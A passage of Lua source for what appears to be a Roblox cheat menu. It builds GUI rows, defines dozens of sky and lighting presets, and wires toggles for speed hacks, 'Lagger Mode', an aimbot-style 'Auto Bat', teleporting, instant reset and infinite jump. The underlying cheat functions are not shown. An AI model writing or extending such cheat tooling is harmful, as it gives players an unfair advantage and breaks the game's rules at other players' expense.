	titleLbl.ZIndex=4
	local subLbl=Instance.new("TextLabel",row)
	subLbl.Size=UDim2.new(1,-66,0,12)
	subLbl.Position=UDim2.new(0,8,0,21)
	subLbl.BackgroundTransparency=1
	subLbl.Text=""
	subLbl.TextColor3=C.subTxt
	subLbl.Font=Enum.Font.GothamBold
	subLbl.TextSize=8
	subLbl.TextXAlignment=Enum.TextXAlignment.Left
	subLbl.ZIndex=4
	local clk=Instance.new("TextButton",row)
	clk.Size=UDim2.new(1,0,1,0)
	clk.BackgroundTransparency=1
	clk.Text=""
	clk.AutoButtonColor=false
	clk.ZIndex=5
	clk.MouseButton1Click:Connect(onClick)
	makeKeyBox(row,keyName,8)
	addToColumn(col,row)
	return function(active,sub)
		sub=sub or""
		subLbl.Text=sub
		if sub==""then
			titleLbl.Position=UDim2.new(0,8,0,0)
			titleLbl.Size=UDim2.new(1,-66,1,0)
		else
			titleLbl.Position=UDim2.new(0,8,0,4)
			titleLbl.Size=UDim2.new(1,-66,0,16)
		end
		local info=TweenInfo.new(0.16,Enum.EasingStyle.Quint,Enum.EasingDirection.Out)
		TweenService:Create(card,info,{
			BackgroundColor3=active and C.modeOn or C.rowBg,
			BackgroundTransparency=active and 0.1 or 0.7,
		}):Play()
		TweenService:Create(titleLbl,info,{TextColor3=active and WHITE_PURE or C.rowLabel}):Play()
		TweenService:Create(subLbl,info,{
			TextColor3=active and Theme.c(255,215,220)or C.subTxt,
		}):Play()
	end
end
local function makeToggleRowInCol(col,label,defaultOn,onToggle,keyName)
	local row=Instance.new("Frame")
	row.Size=UDim2.new(1,0,0,34)
	row.BackgroundTransparency=1
	row.BorderSizePixel=0
	mkRowCard(row)
	local div=Instance.new("Frame",row)
	div.Size=UDim2.new(1,-12,0,1)
	div.Position=UDim2.new(0,6,1,-1)
	div.BackgroundColor3=C.rowBorder
	div.BackgroundTransparency=1
	div.BorderSizePixel=0
	local lbl=Instance.new("TextLabel",row)
	lbl.Size=UDim2.new(1,keyName and-102 or-55,1,0)
	lbl.Position=UDim2.new(0,6,0,0)
	lbl.BackgroundTransparency=1
	lbl.Text=label
	lbl.TextColor3=C.rowLabel
	lbl.Font=Enum.Font.GothamBold
	lbl.TextSize=10
	lbl.TextXAlignment=Enum.TextXAlignment.Left
	lbl.TextTruncate=Enum.TextTruncate.AtEnd
	local pillBg=Instance.new("Frame",row)
	pillBg.Size=UDim2.new(0,34,0,18)
	pillBg.Position=UDim2.new(1,-40,0.5,-9)
	pillBg.BackgroundColor3=defaultOn and C.pillOn or C.pillOff
	pillBg.BackgroundTransparency=defaultOn and 0 or 0.2
	pillBg.BorderSizePixel=0
	pillBg.ZIndex=7
	mkCorner(pillBg,9)
	local pillStroke=mkStroke(pillBg,defaultOn and C.pillOn or C.pillBorder,1)
	pillStroke.Transparency=0.45
	local dot=Instance.new("Frame",pillBg)
	dot.Size=UDim2.new(0,13,0,13)
	dot.Position=defaultOn and UDim2.new(1,-16,0.5,-6)or UDim2.new(0,3,0.5,-6)
	dot.BackgroundColor3=defaultOn and C.dotOn or C.dotOff
	dot.BorderSizePixel=0
	dot.ZIndex=8
	Instance.new("UICorner",dot).CornerRadius=UDim.new(1,0)
	local shine=Instance.new("Frame",dot)
	shine.Size=UDim2.new(1,-4,0,4)
	shine.Position=UDim2.new(0,2,0,2)
	shine.BackgroundColor3=WHITE_PURE
	shine.BackgroundTransparency=0.72
	shine.BorderSizePixel=0
	shine.ZIndex=9
	mkCorner(shine,4)
	local isOn=defaultOn or false
	local function setV(on)
		isOn=on
		local info=TweenInfo.new(0.18,Enum.EasingStyle.Quad,Enum.EasingDirection.Out)
		TweenService:Create(pillBg,info,{
			BackgroundColor3=on and C.pillOn or C.pillOff,
			BackgroundTransparency=on and 0 or 0.2,
		}):Play()
		TweenService:Create(pillStroke,info,{
			Color=on and C.pillOn or C.pillBorder,
			Transparency=on and 0.2 or 0.45,
			Thickness=on and 1.5 or 1,
		}):Play()
		TweenService:Create(dot,info,{
			Position=on and UDim2.new(1,-16,0.5,-6)or UDim2.new(0,3,0.5,-6),
			BackgroundColor3=on and C.dotOn or C.dotOff,
		}):Play()
	end
	local function toggle()
		isOn=not isOn
		setV(isOn)
		if onToggle then
			pcall(onToggle,isOn)
		end
		Config.request()
	end
	local clk=Instance.new("TextButton",row)
	clk.Size=UDim2.new(1,keyName and-102 or-55,1,0)
	clk.BackgroundTransparency=1
	clk.Text=""
	clk.ZIndex=5
	clk.BorderSizePixel=0
	clk.MouseButton1Click:Connect(toggle)
	local pClk=Instance.new("TextButton",pillBg)
	pClk.Size=UDim2.new(1,0,1,0)
	pClk.BackgroundTransparency=1
	pClk.Text=""
	pClk.ZIndex=9
	pClk.BorderSizePixel=0
	pClk.MouseButton1Click:Connect(toggle)
	if keyName then
		makeKeyBox(row,keyName,44)
	end
	addToColumn(col,row)
	return setV,lbl,row
end
local function makeImageSelectorRowInCol(col,title,onStep)
	local row=Instance.new("Frame")
	row.Size=UDim2.new(1,0,0,46)
	row.BackgroundTransparency=1
	row.BorderSizePixel=0
	mkRowCard(row)
	local cap=Instance.new("TextLabel",row)
	cap.Size=UDim2.new(1,-16,0,14)
	cap.Position=UDim2.new(0,8,0,4)
	cap.BackgroundTransparency=1
	cap.Text=title
	cap.TextColor3=C.rowLabel
	cap.Font=Enum.Font.GothamBold
	cap.TextSize=10
	cap.TextXAlignment=Enum.TextXAlignment.Left
	local pillBox=Instance.new("Frame",row)
	pillBox.Size=UDim2.new(1,-16,0,22)
	pillBox.Position=UDim2.new(0,8,0,20)
	pillBox.BackgroundColor3=C.inputBg
	pillBox.BackgroundTransparency=0.08
	pillBox.BorderSizePixel=0
	pillBox.ZIndex=8
	mkCorner(pillBox,11)
	local pst=mkStroke(pillBox,C.inputBorder,1)
	pst.Transparency=0.25
	local preview=Instance.new("Frame",pillBox)
	preview.Size=UDim2.new(1,-52,1,-4)
	preview.Position=UDim2.new(0,26,0,2)
	preview.BackgroundColor3=BLACK_PURE
	preview.BorderSizePixel=0
	preview.ClipsDescendants=true
	preview.ZIndex=9
	mkCorner(preview,7)
	local img=Instance.new("ImageLabel",preview)
	img.Size=UDim2.new(1,0,1,0)
	img.BackgroundTransparency=1
	img.BorderSizePixel=0
	img.ScaleType=Enum.ScaleType.Crop
	img.Image=""
	img.Visible=false
	img.ZIndex=10
	local shade=Instance.new("Frame",preview)
	shade.Size=UDim2.new(1,0,1,0)
	shade.BackgroundColor3=BLACK_PURE
	shade.BackgroundTransparency=0.45
	shade.BorderSizePixel=0
	shade.ZIndex=11
	local name=Instance.new("TextLabel",preview)
	name.Size=UDim2.new(1,0,1,0)
	name.BackgroundTransparency=1
	name.Text=""
	name.TextColor3=WHITE_PURE
	name.TextStrokeColor3=BLACK_PURE
	name.TextStrokeTransparency=0.3
	name.Font=Enum.Font.GothamBlack
	name.TextSize=11
	name.ZIndex=12
	local function arrow(symbol,atRight,dir)
		local b=Instance.new("TextButton",pillBox)
		b.Size=UDim2.new(0,26,1,0)
		b.Position=atRight and UDim2.new(1,-26,0,0)or UDim2.new(0,0,0,0)
		b.BackgroundTransparency=1
		b.Text=symbol
		b.TextColor3=C.redSoft
		b.Font=Enum.Font.GothamBlack
		b.TextSize=20
		b.AutoButtonColor=false
		b.ZIndex=12
		b.MouseEnter:Connect(function()
			TweenService:Create(b,TweenInfo.new(0.1),{TextColor3=WHITE_PURE}):Play()
		end)
		b.MouseLeave:Connect(function()
			TweenService:Create(b,TweenInfo.new(0.15),{TextColor3=C.redSoft}):Play()
		end)
		b.MouseButton1Click:Connect(function()
			onStep(dir)
			Config.request()
		end)
	end
	arrow("‹",false,-1)
	arrow("›",true,1)
	addToColumn(col,row)
	return function(id,label)
		img.Image=id or""
		img.Visible=id~=nil and id~=""
		name.Text=label and label:upper()or""
		name.TextColor3=C.redSoft:Lerp(WHITE_PURE,0.35)
		pst.Color=C.red
	end
end
local function makeSelectorRowInCol(col,title,defaultText,onStep)
	local row=Instance.new("Frame")
	row.Size=UDim2.new(1,0,0,46)
	row.BackgroundTransparency=1
	row.BorderSizePixel=0
	mkRowCard(row)
	local cap=Instance.new("TextLabel",row)
	cap.Size=UDim2.new(1,-16,0,14)
	cap.Position=UDim2.new(0,8,0,4)
	cap.BackgroundTransparency=1
	cap.Text=title
	cap.TextColor3=C.rowLabel
	cap.Font=Enum.Font.GothamBold
	cap.TextSize=10
	cap.TextXAlignment=Enum.TextXAlignment.Left
	local pillBox=Instance.new("Frame",row)
	pillBox.Size=UDim2.new(1,-16,0,22)
	pillBox.Position=UDim2.new(0,8,0,20)
	pillBox.BackgroundColor3=C.inputBg
	pillBox.BackgroundTransparency=0.08
	pillBox.BorderSizePixel=0
	pillBox.ZIndex=8
	mkCorner(pillBox,11)
	local pst=Instance.new("UIStroke",pillBox)
	pst.Color=C.inputBorder
	pst.Thickness=1
	pst.Transparency=0.25
	local lbl=Instance.new("TextLabel",pillBox)
	lbl.Size=UDim2.new(1,-52,1,0)
	lbl.Position=UDim2.new(0,26,0,0)
	lbl.BackgroundTransparency=1
	lbl.Text=defaultText
	lbl.TextColor3=WHITE_PURE
	lbl.Font=Enum.Font.GothamBold
	lbl.TextSize=10
	lbl.TextTruncate=Enum.TextTruncate.AtEnd
	lbl.ZIndex=9
	local function arrow(symbol,atRight,dir)
		local b=Instance.new("TextButton",pillBox)
		b.Size=UDim2.new(0,26,1,0)
		b.Position=atRight and UDim2.new(1,-26,0,0)or UDim2.new(0,0,0,0)
		b.BackgroundTransparency=1
		b.Text=symbol
		b.TextColor3=C.redSoft
		b.Font=Enum.Font.GothamBlack
		b.TextSize=20
		b.AutoButtonColor=false
		b.ZIndex=10
		b.MouseEnter:Connect(function()
			TweenService:Create(b,TweenInfo.new(0.1),{TextColor3=WHITE_PURE}):Play()
		end)
		b.MouseLeave:Connect(function()
			TweenService:Create(b,TweenInfo.new(0.15),{TextColor3=C.redSoft}):Play()
		end)
		b.MouseButton1Click:Connect(function()
			onStep(dir)
			Config.request()
		end)
	end
	arrow("‹",false,-1)
	arrow("›",true,1)
	addToColumn(col,row)
	return lbl
end
function AutoPlay.disableLeft()
	if State.autoLeftEnabled then
		State.autoLeftEnabled=false
		if UI.stack.autoLeft then
			UI.stack.autoLeft.setOn(false)
		end
		if UI.toggles.autoLeft then
			UI.toggles.autoLeft(false)
		end
		AutoPlay.stopLeft()
	end
end
function AutoPlay.disableRight()
	if State.autoRightEnabled then
		State.autoRightEnabled=false
		if UI.stack.autoRight then
			UI.stack.autoRight.setOn(false)
		end
		if UI.toggles.autoRight then
			UI.toggles.autoRight(false)
		end
		AutoPlay.stopRight()
	end
end
do
	local Lighting=game:GetService("Lighting")
	local TAG="_CleanHubSky"
local SKY_PRESETS_LIST={
	"OFF","Crimson","Neon City","Amethyst","Golden Hour","Frost Moon","Rose Gold","Abyss","Matrix",
	"Candy","Retro Sun","Night","Aurora","Sunset","Galaxy","Cyber","Sakura","Pink Night",
	"Blood Moon","Emerald Dawn","Volcanic","Arctic","Midnight Ocean","Vaporwave","Toxic",
	"Solar Eclipse","Hellscape","Heaven","Storm","Sunrise","Deep Space","Lavender Dream","Inferno",
	"Mint Sky",
}
local SKY_PRESETS={
	["OFF"]={kind="off"},
	["Crimson"]={
		clock=21,
		brightness=1.8,
		ambient={105,25,35},
		outAmb={125,35,45},
		sky={stars=2600,moon=20,sun=0,moonTex=true},
		atm={dens=0.55,color={190,40,55},decay={95,12,24},glare=0.8,haze=2.0},
		clouds={cover=0.45,dens=0.5,color={110,28,38}},
	},
	["Neon City"]={
		clock=21.5,
		brightness=2.5,
		ambient={35,65,115},
		outAmb={45,80,135},
		sky={stars=1800,moon=12},
		atm={dens=0.42,color={70,130,255},decay={210,30,210},glare=2.4,haze=2.2},
		clouds={cover=0.4,dens=0.55,color={120,90,200}},
	},
	["Amethyst"]={
		clock=19.5,
		brightness=2.3,
		ambient={95,65,145},
		outAmb={120,85,170},
		sky={stars=3200,moon=18,sun=0,moonTex=true},
		atm={dens=0.48,color={170,100,255},decay={75,40,150},glare=1.1,haze=1.7},
	},
	["Golden Hour"]={
		clock=17.2,
		brightness=3.0,
		ambient={185,135,75},
		outAmb={205,150,85},
		sky={stars=0,sun=22,moon=0},
		atm={dens=0.4,color={255,190,95},decay={255,120,45},glare=2.2,haze=1.8},
		clouds={cover=0.5,dens=0.45,color={255,210,145}},
	},
	["Frost Moon"]={
		clock=0.5,
		brightness=1.8,
		ambient={80,105,145},
		outAmb={95,120,165},
		sky={stars=6500,moon=28,sun=0,moonTex=true},
		atm={dens=0.45,color={125,185,255},decay={45,80,145},glare=0.6,haze=1.4},
		clouds={cover=0.35,dens=0.4,color={180,220,255}},
	},
	["Rose Gold"]={
		clock=18,
		brightness=2.6,
		ambient={170,95,115},
		outAmb={195,120,140},
		sky={stars=300,sun=17,moon=0},
		atm={dens=0.42,color={255,170,185},decay={175,70,95},glare=1.7,haze=1.9},
		clouds={cover=0.55,dens=0.5,color={255,205,195}},
	},
	["Abyss"]={
		clock=1,
		brightness=1.1,
		ambient={25,35,75},
		outAmb={30,45,90},
		sky={stars=9000,moon=16,sun=0,moonTex=true},
		atm={dens=0.28,color={30,60,150},decay={5,10,45},glare=0.2,haze=0.4},
	},
	["Matrix"]={
		clock=2,
		brightness=1.7,
		ambient={35,100,50},
		outAmb={45,115,60},
		sky={stars=2400,moon=10,sun=0},
		atm={dens=0.5,color={70,210,95},decay={20,95,35},glare=1.7,haze=2.1},
		clouds={cover=0.55,dens=0.7,color={35,125,65}},
	},
	["Candy"]={
		clock=14,
		brightness=3.4,
		ambient={180,135,195},
		outAmb={205,155,215},
		sky={stars=1200,moon=0,sun=12},
		atm={dens=0.35,color={255,170,220},decay={125,210,255},glare=1.8,haze=1.5},
		clouds={cover=0.6,dens=0.45,color={250,220,255}},
	},
	["Retro Sun"]={
		clock=16.5,
		brightness=2.6,
		ambient={180,95,155},
		outAmb={205,110,170},
		sky={stars=0,sun=24,moon=0},
		atm={dens=0.46,color={255,150,95},decay={125,45,180},glare=2.5,haze=2.4},
		clouds={cover=0.4,dens=0.5,color={255,185,125}},
	},
	["Night"]={
		clock=22,
		brightness=2,
		ambient={110,100,130},
		outAmb={120,110,140},
		sky={stars=4000,moon=18,sun=0,moonTex=true},
		atm={dens=0.45,color={120,60,180},decay={60,20,100},glare=0.5,haze=1.2},
	},
	["Aurora"]={
		clock=14,
		brightness=3,
		ambient={150,120,150},
		outAmb={160,130,150},
		atm={dens=0.55,color={255,80,200},decay={255,20,150},glare=2.5,haze=3},
		clouds={cover=0.7,dens=0.7,color={255,240,250}},
	},
	["Sunset"]={
		clock=17.2,
		brightness=2.5,
		ambient={170,120,100},
		outAmb={180,130,110},
		sky={stars=0,sun=25,moon=0},
		atm={dens=0.5,color={255,130,60},decay={255,80,30},glare=2,haze=2.5},
		clouds={cover=0.55,dens=0.55,color={255,200,140}},
	},
	["Galaxy"]={
		clock=0,
		brightness=1.5,
		ambient={70,60,100},
		outAmb={80,70,110},
		sky={stars=10000,moon=30,sun=0},
		atm={dens=0.15,color={40,20,80},decay={20,10,50},glare=0.3,haze=0.5},
	},
	["Cyber"]={
		clock=21,
		brightness=2.2,
		ambient={90,130,170},
		outAmb={100,140,180},
		sky={stars=2000,moon=12},
		atm={dens=0.4,color={0,200,255},decay={150,0,255},glare=2,haze=2},
		clouds={cover=0.4,dens=0.6,color={100,200,255}},
	},
	["Sakura"]={
		clock=11,
		brightness=3.5,
		ambient={170,150,160},
		outAmb={180,160,170},
		sky={sun=8},
		atm={dens=0.3,color={255,200,220},decay={255,170,200},glare=1,haze=1.5},
		clouds={cover=0.6,dens=0.4,color={255,250,252}},
	},
	["Pink Night"]={
		clock=23,
		brightness=2.2,
		ambient={120,60,110},
		outAmb={140,70,120},
		sky={stars=5000,moon=22,sun=0,moonTex=true},
		atm={dens=0.5,color={255,80,180},decay={140,30,100},glare=0.7,haze=1.4},
		clouds={cover=0.3,dens=0.5,color={180,90,150}},
	},
	["Blood Moon"]={
		clock=22.5,
		brightness=1.6,
		ambient={130,40,40},
		outAmb={150,50,50},
		sky={stars=1500,moon=28,sun=0,moonTex=true},
		atm={dens=0.6,color={220,30,30},decay={120,10,10},glare=1.4,haze=2},
		clouds={cover=0.5,dens=0.7,color={120,30,30}},
	},
	["Emerald Dawn"]={
		clock=6.5,
		brightness=2.8,
		ambient={130,170,140},
		outAmb={140,180,150},
		sky={sun=18,moon=0,stars=0},
		atm={dens=0.4,color={80,200,140},decay={40,150,90},glare=1.8,haze=2.2},
		clouds={cover=0.5,dens=0.5,color={200,255,220}},
	},
	["Volcanic"]={
		clock=19,
		brightness=2,
		ambient={180,80,40},
		outAmb={200,90,50},
		sky={stars=200,sun=12,moon=0},
		atm={dens=0.75,color={255,60,0},decay={180,20,0},glare=3,haze=3.5},
		clouds={cover=0.8,dens=0.9,color={120,40,20}},
	},
	["Arctic"]={
		clock=9,
		brightness=3.2,
		ambient={200,220,235},
		outAmb={210,230,245},
		sky={sun=10,stars=0,moon=0},
		atm={dens=0.3,color={180,220,255},decay={140,200,240},glare=1.5,haze=1.8},
		clouds={cover=0.7,dens=0.6,color={250,253,255}},
	},
	["Midnight Ocean"]={
		clock=1.5,
		brightness=1.7,
		ambient={60,90,130},
		outAmb={70,100,140},
		sky={stars=6000,moon=24,sun=0,moonTex=true},
		atm={dens=0.5,color={20,60,140},decay={10,30,90},glare=0.6,haze=1.5},
	},
	["Vaporwave"]={
		clock=19.5,
		brightness=2.4,
		ambient={180,120,200},
		outAmb={190,130,210},
		sky={stars=1000,moon=14},
		atm={dens=0.45,color={255,100,220},decay={120,60,255},glare=2.2,haze=2.4},
		clouds={cover=0.55,dens=0.55,color={200,150,255}},
	},
	["Toxic"]={
		clock=13,
		brightness=2.5,
		ambient={140,180,80},
		outAmb={150,190,90},
		atm={dens=0.55,color={100,220,40},decay={60,150,20},glare=1.8,haze=2.6},
		clouds={cover=0.65,dens=0.7,color={180,255,120}},
	},
	["Solar Eclipse"]={
		clock=12,
		brightness=0.9,
		ambient={50,40,60},
		outAmb={60,50,70},
		sky={stars=3500,sun=22,moon=0},
		atm={dens=0.5,color={255,140,40},decay={30,20,40},glare=2.8,haze=1.8},
	},
	["Hellscape"]={
		clock=18,
		brightness=1.8,
		ambient={200,60,30},
		outAmb={220,70,40},
		sky={stars=100,sun=30,moon=0},
		atm={dens=0.85,color={255,30,0},decay={120,0,0},glare=3.5,haze=4},
		clouds={cover=0.95,dens=0.95,color={80,20,10}},
	},
	["Heaven"]={
		clock=12,
		brightness=4,
		ambient={240,235,210},
		outAmb={250,245,220},
		sky={sun=16,moon=0,stars=0},
		atm={dens=0.25,color={255,250,220},decay={255,240,200},glare=3,haze=1.5},
		clouds={cover=0.85,dens=0.5,color={255,255,255}},
	},
	["Storm"]={
		clock=15,
		brightness=1.4,
		ambient={90,90,110},
		outAmb={100,100,120},
		sky={stars=0,sun=6,moon=0},
		atm={dens=0.65,color={80,90,120},decay={40,50,80},glare=0.5,haze=3},
		clouds={cover=0.95,dens=0.95,color={60,65,80}},
	},
	["Sunrise"]={
		clock=6.2,
		brightness=2.8,
		ambient={220,180,130},
		outAmb={230,190,140},
		sky={sun=22,stars=0,moon=0},
		atm={dens=0.45,color={255,180,100},decay={255,140,80},glare=2.4,haze=2.2},
		clouds={cover=0.4,dens=0.4,color={255,220,180}},
	},
	["Deep Space"]={
		clock=0,
		brightness=1,
		ambient={30,25,50},
		outAmb={40,35,60},
		sky={stars=15000,moon=0,sun=0},
		atm={dens=0.08,color={15,5,40},decay={5,0,20},glare=0.2,haze=0.3},
	},
	["Lavender Dream"]={
		clock=18.5,
		brightness=2.6,
		ambient={180,160,220},
		outAmb={190,170,230},
		sky={stars=800,moon=16,sun=0},
		atm={dens=0.4,color={200,160,255},decay={160,120,220},glare=1.4,haze=1.8},
		clouds={cover=0.55,dens=0.5,color={220,200,255}},
	},
	["Inferno"]={
		clock=17.5,
		brightness=2.2,
		ambient={220,100,40},
		outAmb={235,110,50},
		sky={sun=26,moon=0,stars=0},
		atm={dens=0.6,color={255,90,20},decay={200,40,0},glare=3,haze=3.2},
		clouds={cover=0.7,dens=0.7,color={200,80,40}},
	},
	["Mint Sky"]={
		clock=10,
		brightness=3.2,
		ambient={180,230,210},
		outAmb={190,240,220},
		sky={sun=10},
		atm={dens=0.32,color={150,255,210},decay={100,220,180},glare=1.6,haze=1.6},
		clouds={cover=0.55,dens=0.45,color={240,255,250}},
	},
}
	local function c3(t)
		return Color3.fromRGB(t[1],t[2],t[3])
	end
	Sky.list=SKY_PRESETS_LIST
	local function clear()
		for _,child in ipairs(Lighting:GetChildren())do
			if child:GetAttribute(TAG)then
				child:Destroy()
			end
		end
		local terrain=workspace:FindFirstChildOfClass("Terrain")
		if terrain then
			for _,child in ipairs(terrain:GetChildren())do
				if child:GetAttribute(TAG)then
					child:Destroy()
				end
			end
		end
	end
	function Sky.apply(mode)
		local preset=SKY_PRESETS[mode]
		if not preset then
			return false
		end
		clear()
		if preset.kind=="off"then
			Lighting.ClockTime=14
			Lighting.Brightness=2
			Lighting.OutdoorAmbient=Color3.fromRGB(127,127,127)
			Lighting.Ambient=Color3.fromRGB(127,127,127)
			Lighting.FogEnd=100000
			Lighting.GlobalShadows=true
			Sky.current="OFF"
			return true
		end
		Lighting.FogStart=0
		Lighting.FogEnd=100000
		Lighting.FogColor=Color3.fromRGB(200,200,200)
		Lighting.ColorShift_Top=Color3.fromRGB(0,0,0)
		Lighting.ColorShift_Bottom=Color3.fromRGB(0,0,0)
		Lighting.GlobalShadows=true
		Lighting.ClockTime=preset.clock or 14
		Lighting.Brightness=preset.brightness or 2
		if preset.outAmb then
			Lighting.OutdoorAmbient=c3(preset.outAmb)
		end
		if preset.ambient then
			Lighting.Ambient=c3(preset.ambient)
		end
		if preset.sky then
			local s=Instance.new("Sky")
			s:SetAttribute(TAG,true)
			if preset.sky.stars then
				s.StarCount=preset.sky.stars
			end
			if preset.sky.moon then
				s.MoonAngularSize=preset.sky.moon
			end
			if preset.sky.sun then
				s.SunAngularSize=preset.sky.sun
			end
			if preset.sky.moonTex then
				s.MoonTextureId="rbxasset://sky/moon.jpg"
			end
			s.Parent=Lighting
		end
		if preset.atm then
			local a=Instance.new("Atmosphere")
			a:SetAttribute(TAG,true)
			a.Density=preset.atm.dens or 0.3
			a.Color=c3(preset.atm.color)
			a.Decay=c3(preset.atm.decay)
			a.Glare=preset.atm.glare or 1
			a.Haze=preset.atm.haze or 1
			a.Parent=Lighting
		end
		local terrain=workspace:FindFirstChildOfClass("Terrain")
		if preset.clouds and terrain then
			local cl=Instance.new("Clouds")
			cl:SetAttribute(TAG,true)
			cl.Cover=preset.clouds.cover or 0.5
			cl.Density=preset.clouds.dens or 0.5
			cl.Color=c3(preset.clouds.color)
			cl.Parent=terrain
		end
		Sky.current=mode
		return true
	end
	function Sky.step(direction)
		local name
		if direction<0 then
			name="OFF"
		else
			local idx=1
			for i,option in ipairs(SKY_PRESETS_LIST)do
				if option==Sky.current then
					idx=i
					break
				end
			end
			idx=idx+1
			if idx>#SKY_PRESETS_LIST then
				idx=1
			end
			name=SKY_PRESETS_LIST[idx]
		end
		local ok,applied=pcall(Sky.apply,name)
		if UI.skyLabel then
			local shown=(ok and applied)and name or Sky.current
			UI.skyLabel.Text=displayModeName(shown)
		end
	end
	function Sky.isValid(name)
		for _,option in ipairs(SKY_PRESETS_LIST)do
			if option==name then
				return true
			end
		end
		return false
	end
end
local function makePercentSelectorInCol(col,title,initialValue,onStep)
	local row=Instance.new("Frame")
	row.Size=UDim2.new(1,0,0,46)
	row.BackgroundTransparency=1
	row.BorderSizePixel=0
	mkRowCard(row)
	local cap=Instance.new("TextLabel",row)
	cap.Size=UDim2.new(1,-16,0,14)
	cap.Position=UDim2.new(0,8,0,4)
	cap.BackgroundTransparency=1
	cap.Text=title
	cap.TextColor3=C.rowLabel
	cap.Font=Enum.Font.GothamBold
	cap.TextSize=10
	cap.TextXAlignment=Enum.TextXAlignment.Left
	local pill=Instance.new("Frame",row)
	pill.Size=UDim2.new(1,-16,0,22)
	pill.Position=UDim2.new(0,8,0,20)
	pill.BackgroundColor3=C.inputBg
	pill.BackgroundTransparency=0.08
	pill.BorderSizePixel=0
	pill.ZIndex=8
	mkCorner(pill,11)
	local stroke=mkStroke(pill,C.inputBorder,1)
	stroke.Transparency=0.25
	local valueBox=Instance.new("TextBox",pill)
	valueBox.Size=UDim2.new(1,-64,1,0)
	valueBox.Position=UDim2.new(0,32,0,0)
	valueBox.BackgroundTransparency=1
	valueBox.Text=tostring(initialValue)
	valueBox.TextColor3=C.inputTxt
	valueBox.Font=Enum.Font.GothamBold
	valueBox.TextSize=11
	valueBox.ClearTextOnFocus=false
	valueBox.ZIndex=10
	valueBox.TextXAlignment=Enum.TextXAlignment.Center
	local function setValue(n)
		n=math.clamp(math.floor(n/5+0.5)*5,25,200)
		valueBox.Text=tostring(n)
		onStep(n)
	end
	local function arrow(symbol,x,delta)
		local b=Instance.new("TextButton",pill)
		b.Size=UDim2.new(0,30,1,0)
		b.Position=UDim2.new(x,x==0 and 0 or-30,0,0)
		b.BackgroundTransparency=1
		b.Text=symbol
		b.TextColor3=C.redSoft
		b.Font=Enum.Font.GothamBlack
		b.TextSize=20
		b.AutoButtonColor=false
		b.ZIndex=11
		b.MouseButton1Click:Connect(function()
			local current=tonumber(valueBox.Text)or initialValue
			setValue(current+delta*5)
			Config.request()
		end)
	end
	arrow("‹",0,-1)
	arrow("›",1,1)
	valueBox.FocusLost:Connect(function()
		local n=tonumber(valueBox.Text)
		if n then
			setValue(n)
		else
			valueBox.Text=tostring(initialValue)
		end
		Config.request()
	end)
	addToColumn(col,row)
	return valueBox,setValue
end
makeGapInCol(leftCol,2)
makeSectionHeaderInCol(leftCol,"Speed")
makeGapInCol(leftCol,2)
UI.inputs.normal=makeInputRowInCol(leftCol,"Normal Speed",State.normalSpeed,function(n)
	if n>0 and n<=500 then
		State.normalSpeed=n
	end
end)
UI.inputs.carry=makeInputRowInCol(leftCol,"Carry Speed",State.carrySpeed,function(n)
	if n>0 and n<=500 then
		State.carrySpeed=n
	end
end)
UI.inputs.lagger=makeInputRowInCol(leftCol,"Lagger Normal",State.laggerSpeed,function(n)
	if n>0 and n<=500 then
		State.laggerSpeed=n
	end
end)
UI.inputs.laggerCarry=makeInputRowInCol(leftCol,"Lagger Carry",State.laggerCarrySpeed,function(n)
	if n>=0 and n<=500 then
		State.laggerCarrySpeed=n
	end
end)
Speed.carryRow=makeModeRowInCol(leftCol,"Carry Mode","speed",function()
	Speed.toggleCarry()
end)
Speed.lagRow=makeModeRowInCol(leftCol,"Lagger Mode","lagger",function()
	Speed.cycleLagger()
end)
UI.toggles.autoCarry=makeToggleRowInCol(leftCol,"Auto Carry",State.autoCarryEnabled,function(on)
	State.autoCarryEnabled=on
	if AutoCarry.update then
		pcall(AutoCarry.update)
	end
	Config.request()
end)
makeGapInCol(leftCol,4)
makeSectionHeaderInCol(leftCol,"Movement")
makeGapInCol(leftCol,2)
UI.toggles.autoLeft=makeToggleRowInCol(leftCol,"Auto Left",false,function(on)
	if on then
		AutoPlay.disableRight()
	end
	State.autoLeftEnabled=on
	if on then
		AutoPlay.startLeft()
	else
		AutoPlay.stopLeft()
	end
	if UI.stack.autoLeft then
		UI.stack.autoLeft.setOn(on)
	end
end,"autoLeft")
UI.toggles.autoRight=makeToggleRowInCol(leftCol,"Auto Right",false,function(on)
	if on then
		AutoPlay.disableLeft()
	end
	State.autoRightEnabled=on
	if on then
		AutoPlay.startRight()
	else
		AutoPlay.stopRight()
	end
	if UI.stack.autoRight then
		UI.stack.autoRight.setOn(on)
	end
end,"autoRight")
UI.menuToggles.aimbot=makeToggleRowInCol(leftCol,"Auto Bat",false,function(on)
	local r=UI.stack.aimbot
	if r and r.isOn()~=on then
		r.tap()
	end
end,"aimbot")
UI.menuToggles.drop=makeToggleRowInCol(leftCol,"Drop BR",false,function(on)
	local r=UI.stack.drop
	if r and r.isOn()~=on then
		r.tap()
	end
end,"drop")
UI.toggles.tpDown=makeToggleRowInCol(leftCol,"TP Down",false,function(on)
	if not on then
		return
	end
	TpDown.now()
	if UI.stack.tpDown then
		UI.stack.tpDown.flash()
	end
	task.delay(0.25,function()
		if UI.toggles.tpDown then
			UI.toggles.tpDown(false)
		end
	end)
end,"tpDown")
UI.toggles.instaReset=makeToggleRowInCol(leftCol,"Insta Reset",false,function(on)
	if not on then
		return
	end
	Remote.reset()
	task.delay(0.25,function()
		if UI.toggles.instaReset then
			UI.toggles.instaReset(false)
		end
	end)
end,"instaReset")
UI.toggles.infJump=makeToggleRowInCol(leftCol,"Infinite Jump",false,function(on)
	State.infJumpEnabled=on
	if not on and InfJump.resetHold then
		InfJump.resetHold()
	end
end,"infJump")
UI.toggles.autoTpDown=makeToggleRowInCol(leftCol,"Auto TP Down",false,function(on)
	State.autoTpDownEnabled=on
	if on then
		TpDown.startAuto()
	else
		TpDown.stopAuto()
	end
end)
UI.inputs.tpHeight=makeInputRowInCol(leftCol,"TP Height",State.autoTpDownHeight,function(n)
	if n>=1 and n<=500 then
		State.autoTpDownHeight=n
	end
end)
local function makeSegmentRowInCol(col,label,options,current,onPick)
	local SEG_W=32
	local row=Instance.new("Frame")
	row.Size=UDim2.new(1,0,0,34)
	row.BackgroundTransparency=1
	row.BorderSizePixel=0
	mkRowCard(row)
	local lbl=Instance.new("TextLabel",row)
	lbl.Size=UDim2.new(1,-(SEG_W*#options+20),1,0)
	lbl.Position=UDim2.new(0,6,0,0)
	lbl.BackgroundTransparency=1
	lbl.Text=label
	lbl.TextColor3=C.rowLabel
	lbl.Font=Enum.Font.GothamBold
